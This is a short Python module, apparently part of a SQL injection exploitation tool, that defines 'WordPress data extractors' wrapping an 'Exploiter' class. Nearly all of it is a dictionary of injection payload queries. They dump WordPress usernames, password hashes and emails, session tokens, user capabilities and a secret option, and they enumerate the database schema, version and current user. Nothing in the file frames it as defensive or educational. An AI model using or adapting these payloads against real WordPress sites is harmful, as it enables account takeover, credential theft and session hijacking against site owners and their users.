"""
High-level WordPress data extractors. Wraps the Exploiter with WP-aware queries.
"""

WP_QUERIES = {
    "wp_users": (
        "SELECT GROUP_CONCAT(ID,0x7c,user_login,0x7c,user_pass,0x7c,"
        "user_email SEPARATOR 0x0a) FROM wp_users"
    ),
    "wp_options_secret": (
        "SELECT option_value FROM wp_options WHERE option_name='secret'"
    ),
    "wp_usermeta_caps": (
        "SELECT GROUP_CONCAT(user_id,0x7c,meta_value SEPARATOR 0x0a) "
        "FROM wp_usermeta WHERE meta_key='wp_capabilities'"
    ),
    "wp_session_tokens": (
        "SELECT meta_value FROM wp_usermeta WHERE meta_key='session_tokens'"
    ),
    "schema": (
        "SELECT GROUP_CONCAT(table_name SEPARATOR 0x0a) FROM "
        "information_schema.tables WHERE table_schema=database()"
    ),
    "version": "SELECT version()",
    "current_user": "SELECT current_user()",
    "current_db": "SELECT database()",
}


def get_query(name):
    return WP_QUERIES.get(name)


def list_queries():
    return list(WP_QUERIES.keys())
